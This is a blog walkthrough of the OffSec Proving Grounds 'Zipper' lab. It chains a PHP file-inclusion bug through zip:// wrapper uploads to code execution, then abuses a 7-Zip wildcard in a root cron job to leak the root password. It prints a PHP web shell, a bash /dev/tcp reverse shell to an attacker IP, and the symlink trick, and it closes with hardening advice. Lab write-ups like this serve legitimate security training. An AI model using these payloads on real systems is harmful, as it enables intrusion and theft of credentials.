---
layout: post
title: "Offsec Proving Grounds - Zipper Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-27
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, lfi, rce, privilege-escalation, linux, wildcard, 7zip]
img: ":2025-12-27/Pasted-image-20251227211846.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Zipper  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit a target by leveraging Local File Inclusion (LFI) vulnerabilities combined with PHP wrapper exploitation to achieve Remote Code Execution (RCE). We then escalate privileges by exploiting a wildcard vulnerability in a cron job that uses 7zip, allowing us to read sensitive files and obtain root credentials.

**OS:** Linux (Ubuntu)

**Flags:**
- local.txt: `8c7603f02cd3a7539387893205409294`
- proof.txt: (obtained via root access)

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `rustscan`:

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Results:**

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 61 OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 c1:99:4b:95:22:25:ed:0f:85:20:d3:63:b4:48:bb:cf (RSA)
|   256 0f:44:8b:ad:ad:95:b8:22:6a:f0:36:ac:19:d0:0e:f3 (ECDSA)
|   256 32:e1:2a:6c:cc:7c:e6:3e:23:f4:80:8d:33:ce:9b:3a (ED25519)
80/tcp open  http    syn-ack ttl 61 Apache httpd 2.4.41 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Zipper
```

**Findings:**
- Port 22 (SSH) - OpenSSH 8.2p1 Ubuntu
- Port 80 (HTTP) - Apache httpd 2.4.41 running on Ubuntu

### HTTP Enumeration

Visiting `http://<target>/` reveals a simple web application:

![:zipper-home](:2025-12-27/Pasted-image-20251227211846.png)

The website appears to be a basic file management interface.

![:zipper-interface](:2025-12-27/Pasted-image-20251227211902.png)

Exploring the site, we find several interesting pages:

![:zipper-nav](:2025-12-27/Pasted-image-20251227212125.png)

![:zipper-page](:2025-12-27/Pasted-image-20251227212147.png)

### Directory Enumeration

Using `wfuzz` to discover hidden directories and files:

```bash
wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt --hc 404 http://$ip/FUZZ
```

![:wfuzz-results](:2025-12-27/Pasted-image-20251227230512.png)

**Key findings:**
- `/upload` - File upload functionality
- Various PHP pages with potential LFI vulnerabilities

---

## Vulnerability Analysis

### Vulnerability Identified

**Type:** Local File Inclusion (LFI) + PHP Wrapper Exploitation + Wildcard Privilege Escalation  
**Severity:** Critical

The web application contains an LFI vulnerability that can be exploited using PHP wrappers to read arbitrary files and achieve remote code execution.

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| rustscan | Port scanning |
| wfuzz | Directory enumeration |
| Burp Suite | Request manipulation |
| PHP wrappers | LFI exploitation |
| Netcat | Reverse shell listener |

### Step 1: Identifying the LFI Vulnerability

Testing the application, we discover a parameter vulnerable to LFI:

![:lfi-test](:2025-12-27/Pasted-image-20251227212333.png)

![:lfi-confirm](:2025-12-27/Pasted-image-20251227212403.png)

The `file` parameter in the URL allows us to read arbitrary files on the system.

### Step 2: Exploiting LFI with PHP Wrappers

According to [HackTricks - LFI/RFI using PHP wrappers](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html?highlight=LFI#lfi--rfi-using-php-wrappers--protocols) and [Hackviser - LFI/RFI Tactics](https://hackviser.com/tactics/pentesting/web/lfi-rfi), we can use PHP wrappers to read and encode file contents.

![:php-wrapper-docs](:2025-12-27/Pasted-image-20251227215948.png)

Using the `php://filter` wrapper with base64 encoding to read the `home` page source:

```
http://<target>/index.php?file=php://filter/convert.base64-encode/resource=home
```

![:php-filter](:2025-12-27/Pasted-image-20251227220302.png)

This returns the base64-encoded source code of the page:

![:base64-output](:2025-12-27/Pasted-image-20251227221852.png)

Decoding the base64 reveals the PHP source code, which helps us understand the application's functionality.

### Step 3: Discovering the Upload Functionality

Exploring further, we find an `/upload` endpoint:

![:upload-page](:2025-12-27/Pasted-image-20251227221913.png)

This upload functionality accepts files and stores them in the `/uploads` directory.

### Step 4: Exploiting LFI via ZIP Wrapper for RCE

According to multiple resources:
- [Rio Asmara - PHP Zip Wrapper for RCE](https://rioasmara.com/2021/07/25/php-zip-wrapper-for-rce/?source=post_page-----b49a52ed8e38---------------------------------------)
- [HackTricks - Via Zip File Upload](https://book.hacktricks.wiki/en/404.html#via-zip-fie-upload)
- [Hackviser - LFI/RFI Tactics](https://hackviser.com/tactics/pentesting/web/lfi-rfi)

We can combine the file upload with the LFI vulnerability using the `zip://` wrapper to achieve RCE.

![:zip-wrapper-docs](:2025-12-27/Pasted-image-20251227223844.png)

**Step 4.1:** Create a PHP payload file named `cmdpayload.php`:

```php
<?php echo system($_GET['cmd']); ?>
```

**Step 4.2:** Compress it into a ZIP file and upload it to the webapp. The server returns the uploaded filename (e.g., `upload_1766905693.zip`).

**Step 4.3:** Use the LFI vulnerability with the `zip://` wrapper to execute our payload:

```
http://<target>/index.php?file=zip://uploads/upload_1766905693.zip%23cmdpayload&cmd=whoami
```

Breaking down the URL:
- `zip://` - PHP wrapper to access ZIP archives
- `uploads/upload_1766905693.zip` - Path to our uploaded ZIP file
- `%23` - URL-encoded `#` character (used to specify the file inside the ZIP)
- `cmdpayload` - The PHP file inside the ZIP (without `.php` extension)
- `&cmd=whoami` - Command to execute via our payload

![:rce-success](:2025-12-27/Pasted-image-20251227231147.png)

Success! We have achieved remote code execution.

### Step 5: Obtaining a Reverse Shell

Now we'll use our RCE to get a reverse shell. Create a bash reverse shell payload:

```bash
bash -c 'bash -i >& /dev/tcp/192.168.45.245/443 0>&1'
```

URL-encode it using Burp Suite:

![:url-encode](:2025-12-27/Pasted-image-20251227231552.png)

Start a Netcat listener:

```bash
nc -lvp 443
```

Execute the payload via the LFI:

![:reverse-shell-trigger](:2025-12-27/Pasted-image-20251227223903.png)

We receive a reverse shell:

![:shell-received](:2025-12-27/Pasted-image-20251227224026.png)

Upgrade to a fully interactive TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Press Ctrl+Z
stty raw -echo; fg
```

![:tty-upgrade](:2025-12-27/Pasted-image-20251227224631.png)

---

## Post-Exploitation

### Access Achieved

**User:** www-data  
**Privilege Level:** User → Root (via wildcard exploitation)

### Privilege Escalation

#### Enumeration

Exploring the system, we find interesting files in `/opt`:

![:opt-directory](:2025-12-27/Pasted-image-20251227224659.png)

![:backup-script](:2025-12-27/Pasted-image-20251227224946.png)

Examining `/opt/backup.sh`:

![:backup-script-content](:2025-12-27/Pasted-image-20251227225010.png)

![:backup-script-analysis](:2025-12-27/Pasted-image-20251227225035.png)

The script uses `7z` to compress all files in `/var/www/html/uploads` and saves them to `/opt/backups/backup.zip` with a password from `/root/secret`.

**Key observations:**
- The script uses a wildcard `*.zip` in the `7za` command
- Output is logged to `/opt/backups/backup.log`
- The script likely runs as root via cron

#### Exploiting 7zip Wildcard Vulnerability

According to [HackTricks - Wildcards Spare Tricks](https://book.hacktricks.xyz/linux-unix/privilege-escalation/wildcards-spare-tricks#7z), the wildcard in 7zip commands can be exploited.

7zip includes a [listfile feature](https://sevenzip.osdn.jp/chm/cmdline/syntax.htm) that allows specifying filenames via a file prefixed with `@`.

**Exploitation Strategy:**
1. Create a symbolic link named `@rootie.zip` that points to `/root/secret`
2. When the backup script runs, 7zip will interpret `@rootie.zip` as a listfile
3. 7zip will try to read `/root/secret` and include it in the archive
4. Any errors (including file contents) will be logged to `/opt/backups/backup.log`

**Step 1:** Create the symbolic link in `/var/www/html/uploads/`:

```bash
ln -s /root/secret @rootie.zip
```

![:symlink-creation](:2025-12-27/Pasted-image-20251227232230.png)

**Step 2:** Wait for the cron job to execute. We can monitor processes using `pspy`:

![:pspy-monitoring](:2025-12-27/Pasted-image-20251227232624.png)

The cron job runs periodically:

![:cron-execution](:2025-12-27/Pasted-image-20251227233449.png)

**Step 3:** Check the backup log for the leaked password:

```bash
cat /opt/backups/backup.log
```

![:password-leaked](:2025-12-27/Pasted-image-20251227232348.png)

The log reveals the root password: **`WildCardsGoingWild`**

**Step 4:** Switch to root:

```bash
su root
Password: WildCardsGoingWild
```

![:root-access](:2025-12-27/Pasted-image-20251227233718.png)

Success! We now have root access:

![:proof-flag](:2025-12-27/Pasted-image-20251227234307.png)

---

## Alternative Privilege Escalation: PwnKit

During enumeration, we also discovered that the system is vulnerable to **PwnKit** (CVE-2021-4034):

![:pwnkit-vuln](:2025-12-27/Pasted-image-20251227230250.png)

PwnKit is a memory corruption vulnerability in polkit's `pkexec` that allows any unprivileged user to gain root privileges. This could serve as an alternative privilege escalation path.

---

## Key Findings & Lessons Learned

### What Worked Well
- **LFI exploitation** using PHP wrappers to read source code and understand application logic
- **ZIP wrapper abuse** combining file upload with LFI to achieve RCE
- **Wildcard exploitation** in 7zip to leak sensitive files via error messages
- **Symbolic link abuse** to redirect file operations to arbitrary paths

### Challenges Encountered
- **Challenge:** Understanding how to leverage the file upload with LFI
- **Resolution:** Researched PHP wrapper exploitation techniques and discovered the `zip://` wrapper method

- **Challenge:** Finding a privilege escalation path from www-data
- **Resolution:** Thorough enumeration revealed the backup script with wildcard vulnerability

### Key Takeaways
- Always test for LFI vulnerabilities with PHP wrappers (`php://filter`, `zip://`, `data://`, etc.)
- File upload + LFI = potential RCE via wrapper exploitation
- Wildcard characters in scripts can be exploited, especially with tools like `tar`, `7z`, `rsync`, etc.
- Symbolic links can redirect file operations to read sensitive files
- Cron jobs running as root are prime targets for privilege escalation
- Error messages and logs can leak sensitive information

### Security Recommendations
1. **Input Validation:** Sanitize all user input, especially file paths
2. **Disable PHP Wrappers:** Disable dangerous PHP wrappers in `php.ini` if not needed
3. **File Upload Security:** Validate file types, use random filenames, store uploads outside webroot
4. **Avoid Wildcards:** Never use wildcards in privileged scripts; use explicit file paths
5. **Secure Cron Jobs:** Ensure cron jobs running as root follow the principle of least privilege
6. **Log Security:** Restrict access to log files that may contain sensitive information

---

## References

- [HackTricks - LFI/RFI using PHP Wrappers](https://book.hacktricks.wiki/en/pentesting-web/file-inclusion/index.html?highlight=LFI#lfi--rfi-using-php-wrappers--protocols)
- [Hackviser - LFI/RFI Tactics](https://hackviser.com/tactics/pentesting/web/lfi-rfi)
- [Rio Asmara - PHP Zip Wrapper for RCE](https://rioasmara.com/2021/07/25/php-zip-wrapper-for-rce/)
- [HackTricks - Wildcards Spare Tricks](https://book.hacktricks.xyz/linux-unix/privilege-escalation/wildcards-spare-tricks#7z)
- [7-Zip Command Line Syntax](https://sevenzip.osdn.jp/chm/cmdline/syntax.htm)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-27
